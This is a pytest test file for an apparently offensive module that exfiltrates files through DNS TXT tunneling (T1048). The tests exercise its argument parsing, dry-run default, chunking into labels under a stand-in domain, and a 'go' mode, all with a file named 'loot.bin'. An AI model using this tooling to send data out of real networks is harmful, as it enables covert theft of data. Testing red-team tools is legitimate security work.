#!/usr/bin/env python3
"""Tests for src/net/exfil_dns.py — DNS TXT tunneling exfiltration (T1048)."""

from __future__ import annotations

import pytest

from net import exfil_dns


def test_parse_args_requires_target():
    with pytest.raises(SystemExit):
        exfil_dns.parse_args([])


def test_parse_args_defaults_to_dry_run():
    ns = exfil_dns.parse_args(
        ["--target", "example.com", "--domain", "mago.team", "--file", "/tmp/loot.bin"]
    )
    assert ns.target == "example.com"
    assert ns.go is False


def test_command_for_contains_target_and_domain():
    cmd = exfil_dns.command_for("example.com", domain="mago.team", file="/tmp/loot.bin")
    assert "example.com" in cmd
    assert "mago.team" in cmd


def test_chunk_for_excil_splits_into_labels():
    chunks = exfil_dns.chunk_for_exfil(b"hello world", "mago.team")
    assert isinstance(chunks, list)
    assert all(c.endswith(".mago.team") for c in chunks)


def test_execute_dry_run_returns_command_without_network():
    result = exfil_dns.execute(
        "example.com", domain="mago.team", file="/tmp/loot.bin", go=False
    )
    assert result["go"] is False
    assert result["target"] == "example.com"
    assert "command" in result


def test_execute_go_returns_command():
    result = exfil_dns.execute(
        "example.com", domain="mago.team", file="/tmp/loot.bin", go=True
    )
    assert result["go"] is True
    assert "command" in result


def test_main_dry_run_prints_json(capsys):
    rc = exfil_dns.main(
        ["--target", "example.com", "--domain", "mago.team", "--file", "/tmp/loot.bin", "--json"]
    )
    assert rc == 0
    out = capsys.readouterr().out
    assert '"target"' in out
